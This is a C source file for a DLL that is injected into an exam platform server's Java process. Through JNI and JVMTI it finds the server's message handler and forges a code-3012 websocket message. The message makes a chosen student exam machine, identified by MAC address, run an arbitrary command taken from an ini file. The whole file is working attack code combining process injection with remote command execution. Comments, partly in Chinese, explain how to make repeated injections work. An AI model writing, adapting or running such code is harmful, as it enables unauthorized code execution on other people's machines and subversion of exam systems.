/*
 * push3012.c -- DLL injected into the UTP server's java.exe.
 *
 * It attaches to the running JVM with plain JNI (JNI_GetCreatedJavaVMs), finds
 * the Spring singleton com.iflytek.utp.service.socketIo.MessageEventHandler by
 * tagging its heap instances through JVMTI, builds a WebsocketMsg(code=3012)
 * and calls handlerSingleton(msg, room, ecpKey, "agent") so that exactly one
 * exam machine (identified by its MAC) receives the command.  The 3012 branch
 * in ExamClientAgentMK.exe runs the "data" string with system("start ...").
 *
 * All parameters come from push3012.ini next to this DLL:
 *   code=3012
 *   message=cmd
 *   type=agent
 *   room=1
 *   ecpkey=AA-BB-CC-DD-EE-FF
 *   data=<command executed by the student agent>
 *
 * A short trace is written to push3012.log next to the DLL.
 *
 * Build (32-bit, matches the product JRE):
 *   i686-w64-mingw32-gcc -O2 -shared -o win/push3012.dll src/push3012.c \
 *       -Iwin -I<jdk8>/include -lws2_32
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
/* windows.h turns some JVMTI entry-point names (struct fields) into A/W macros */
#undef GetClassName
#undef SuspendThread
#undef ResumeThread
#undef GetCurrentThread
#include <stdio.h>
#include <stdlib.h>
#include <stdarg.h>
#include <string.h>
#include <jni.h>
#include <jvmti.h>

static HINSTANCE g_inst;
static char g_dir[MAX_PATH];

static void plog(const char *fmt, ...) {
    char path[MAX_PATH], buf[1024];
    FILE *f;
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    snprintf(path, sizeof(path), "%s\\push3012.log", g_dir);
    f = fopen(path, "a");
    if (!f) return;
    fprintf(f, "%s\r\n", buf);
    fclose(f);
}

static void trim(char *s) {
    size_t n = strlen(s);
    while (n && (s[n - 1] == '\r' || s[n - 1] == '\n' || s[n - 1] == ' ' || s[n - 1] == '\t'))
        s[--n] = 0;
    while (*s == ' ' || *s == '\t') memmove(s, s + 1, strlen(s));
}

static void read_ini(char *room, char *ecpkey, char *type, char *message,
                     char *data, DWORD cap, int *code) {
    char path[MAX_PATH], line[4096];
    FILE *f;
    room[0] = ecpkey[0] = message[0] = 0;
    strcpy(type, "agent");
    data[0] = 0;
    *code = 3012;
    snprintf(path, sizeof(path), "%s\\push3012.ini", g_dir);
    f = fopen(path, "r");
    if (!f) return;
    while (fgets(line, sizeof(line), f)) {
        char *eq;
        trim(line);
        if (line[0] == '#' || line[0] == ';' || !line[0]) continue;
        eq = strchr(line, '=');
        if (!eq) continue;
        *eq++ = 0;
        trim(line);
        trim(eq);
        if (!strcmp(line, "room")) { strncpy(room, eq, 63); room[63] = 0; }
        else if (!strcmp(line, "ecpkey")) { strncpy(ecpkey, eq, 127); ecpkey[127] = 0; }
        else if (!strcmp(line, "type")) { strncpy(type, eq, 31); type[31] = 0; }
        else if (!strcmp(line, "message")) { strncpy(message, eq, 63); message[63] = 0; }
        else if (!strcmp(line, "data")) { strncpy(data, eq, (size_t)cap - 1); data[cap - 1] = 0; }
        else if (!strcmp(line, "code")) *code = atoi(eq);
    }
    fclose(f);
}

static jvmtiIterationControl JNICALL tag_handler(jlong class_tag, jlong size,
                                                 jlong *tag_ptr, void *user_data) {
    (void)class_tag; (void)size; (void)user_data;
    *tag_ptr = 0x3012;
    return JVMTI_ITERATION_CONTINUE;
}

/* Tag every instance of the class, then ask JVMTI for the tagged objects.
 * GetObjectsWithTags returns JNI local references, which is what we need. */
static jobject find_handler(jvmtiEnv *jvmti, jclass handler_cls) {
    jlong tag = 0x3012;
    jint count = 0;
    jobject *objects = NULL;
    jlong *tags = NULL;
    jvmtiError err;

    err = (*jvmti)->IterateOverInstancesOfClass(jvmti, handler_cls,
                                                JVMTI_HEAP_OBJECT_EITHER,
                                                tag_handler, NULL);
    if (err != JVMTI_ERROR_NONE) {
        plog("[!] IterateOverInstancesOfClass=%d", (int)err);
        return NULL;
    }
    err = (*jvmti)->GetObjectsWithTags(jvmti, 1, &tag, &count, &objects, &tags);
    if (err != JVMTI_ERROR_NONE || count < 1 || !objects) {
        plog("[!] GetObjectsWithTags=%d count=%d", (int)err, (int)count);
        if (objects) (*jvmti)->Deallocate(jvmti, (unsigned char *)objects);
        if (tags) (*jvmti)->Deallocate(jvmti, (unsigned char *)tags);
        return NULL;
    }
    plog("[*] handler instances=%d", (int)count);
    (*jvmti)->Deallocate(jvmti, (unsigned char *)tags);
    /* objects[] itself is freed after we keep objects[0] as a local ref */
    {
        jobject h = objects[0];
        (*jvmti)->Deallocate(jvmti, (unsigned char *)objects);
        return h;
    }
}

static DWORD WINAPI agent_main(LPVOID unused) {
    char room[64], ecpkey[128], type[32], message[64];
    char data[2048];
    int code = 3012;
    HMODULE jvm;
    typedef jint (JNICALL *GetVMsFn)(JavaVM **, jsize, jsize *);
    GetVMsFn get_vms;
    JavaVM *vm = NULL;
    jsize nvms = 0;
    JNIEnv *env = NULL;
    jvmtiEnv *jvmti = NULL;
    jvmtiCapabilities caps;
    jvmtiError err;
    jint nclasses = 0;
    jclass *classes = NULL;
    jclass handler_cls = NULL, msg_cls = NULL;
    jobject handler = NULL;
    (void)unused;

    Sleep(300);
    read_ini(room, ecpkey, type, message, data, sizeof(data), &code);
    plog("---- push3012 ----");
    plog("[*] code=%d room=%s ecpkey=%s type=%s", code, room, ecpkey, type);
    if (!ecpkey[0] || !data[0]) { plog("[!] 缺少 ecpkey 或 data"); return 0; }

    jvm = GetModuleHandleA("jvm.dll");
    if (!jvm) jvm = LoadLibraryA("jvm.dll");
    if (!jvm) { plog("[!] 当前进程未加载 jvm.dll"); return 0; }

    get_vms = (GetVMsFn)(void *)GetProcAddress(jvm, "JNI_GetCreatedJavaVMs");
    if (!get_vms)
        get_vms = (GetVMsFn)(void *)GetProcAddress(jvm, "_JNI_GetCreatedJavaVMs@12");
    if (!get_vms) { plog("[!] 找不到 JNI_GetCreatedJavaVMs"); return 0; }

    if (get_vms(&vm, 1, &nvms) != JNI_OK || !vm || nvms < 1) {
        plog("[!] 没有已创建的 JVM"); return 0;
    }
    if ((*vm)->AttachCurrentThread(vm, (void **)&env, NULL) != JNI_OK || !env) {
        plog("[!] AttachCurrentThread 失败"); return 0;
    }
    if ((*vm)->GetEnv(vm, (void **)&jvmti, JVMTI_VERSION_1_2) != JNI_OK || !jvmti) {
        plog("[!] GetEnv(JVMTI) 失败");
        (*vm)->DetachCurrentThread(vm);
        return 0;
    }
    memset(&caps, 0, sizeof(caps));
    caps.can_tag_objects = 1;
    err = (*jvmti)->AddCapabilities(jvmti, &caps);
    plog("[*] AddCapabilities(can_tag_objects)=%d", (int)err);

    err = (*jvmti)->GetLoadedClasses(jvmti, &nclasses, &classes);
    plog("[*] GetLoadedClasses=%d n=%d", (int)err, (int)nclasses);
    if (err == JVMTI_ERROR_NONE) {
        jint i;
        for (i = 0; i < nclasses; i++) {
            char *sig = NULL;
            if ((*jvmti)->GetClassSignature(jvmti, classes[i], &sig, NULL) != JVMTI_ERROR_NONE || !sig)
                continue;
            if (!strcmp(sig, "Lcom/iflytek/utp/service/socketIo/MessageEventHandler;"))
                handler_cls = classes[i];
            else if (!strcmp(sig, "Lcom/iflytek/utp/commons/common/WebsocketMsg;"))
                msg_cls = classes[i];
            (*jvmti)->Deallocate(jvmti, (unsigned char *)sig);
            if (handler_cls && msg_cls) break;
        }
    }
    if (!handler_cls || !msg_cls) {
        plog("[!] 未找到类 handler=%p msg=%p", (void *)handler_cls, (void *)msg_cls);
        goto done;
    }
    plog("[+] 已找到 MessageEventHandler / WebsocketMsg");

    handler = find_handler(jvmti, handler_cls);
    if (!handler) { plog("[!] 未找到 MessageEventHandler 实例"); goto done; }
    plog("[+] 已取得 MessageEventHandler 实例");

    {
        jclass hcls = (*env)->GetObjectClass(env, handler);
        jmethodID mid;
        jobject msg, boxed;
        jmethodID ctor, valueOf, setCode, setMessage, setData;
        jclass int_cls;
        jstring jroom, jkey, jtype, jmsg, jdata;
        jboolean ok;

        mid = (*env)->GetMethodID(env, hcls, "handlerSingleton",
              "(Lcom/iflytek/utp/commons/common/WebsocketMsg;Ljava/lang/String;"
              "Ljava/lang/String;Ljava/lang/String;)Z");
        if (!mid) { plog("[!] 找不到 handlerSingleton"); goto done; }

        ctor = (*env)->GetMethodID(env, msg_cls, "<init>", "()V");
        setCode = (*env)->GetMethodID(env, msg_cls, "setCode", "(Ljava/lang/Integer;)V");
        setMessage = (*env)->GetMethodID(env, msg_cls, "setMessage", "(Ljava/lang/String;)V");
        setData = (*env)->GetMethodID(env, msg_cls, "setData", "(Ljava/lang/Object;)V");
        int_cls = (*env)->FindClass(env, "java/lang/Integer");
        valueOf = int_cls ? (*env)->GetStaticMethodID(env, int_cls, "valueOf",
                                                      "(I)Ljava/lang/Integer;") : NULL;
        if (!ctor || !setCode || !setMessage || !setData || !valueOf) {
            plog("[!] 构造 WebsocketMsg 失败");
            goto done;
        }

        msg = (*env)->NewObject(env, msg_cls, ctor);
        boxed = (*env)->CallStaticObjectMethod(env, int_cls, valueOf, (jint)code);
        (*env)->CallVoidMethod(env, msg, setCode, boxed);
        jmsg = (*env)->NewStringUTF(env, message);
        (*env)->CallVoidMethod(env, msg, setMessage, jmsg);
        jdata = (*env)->NewStringUTF(env, data);
        (*env)->CallVoidMethod(env, msg, setData, jdata);
        jroom = (*env)->NewStringUTF(env, room);
        jkey = (*env)->NewStringUTF(env, ecpkey);
        jtype = (*env)->NewStringUTF(env, type);

        ok = (*env)->CallBooleanMethod(env, handler, mid, msg, jroom, jkey, jtype);
        if ((*env)->ExceptionCheck(env)) {
            (*env)->ExceptionDescribe(env);
            (*env)->ExceptionClear(env);
            plog("[!] handlerSingleton 抛出异常");
        } else {
            plog("[+] handlerSingleton(%s,%s,%s) -> %s", room, ecpkey, type,
                 ok ? "true" : "false");
        }
    }

done:
    if (jvmti && classes) (*jvmti)->Deallocate(jvmti, (unsigned char *)classes);
    (*vm)->DetachCurrentThread(vm);
    return 0;
}

/* 关键：inject.exe 用 LoadLibraryA 注入。同一个 DLL 第二次 LoadLibrary 只会
 * 增加引用计数并直接返回已有模块，**不会再次调用 DllMain**，所以如果不卸载，
 * 第二次及以后的下发（包括返回列表后重新连接）都是空操作。
 * 每次执行完主动释放注入时拿到的那一份引用并退出线程，下一次 LoadLibrary
 * 才会重新走 DLL_PROCESS_ATTACH，重新读取 ini 并投递命令。 */
static DWORD WINAPI agent_entry(LPVOID unused) {
    agent_main(unused);
    FreeLibraryAndExitThread(g_inst, 0);
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE inst, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        char *p;
        g_inst = inst;
        GetModuleFileNameA(inst, g_dir, MAX_PATH);
        p = strrchr(g_dir, '\\');
        if (p) *p = 0;
        DisableThreadLibraryCalls(inst);
        CreateThread(NULL, 0, agent_entry, NULL, 0, NULL);
    }
    return TRUE;
}
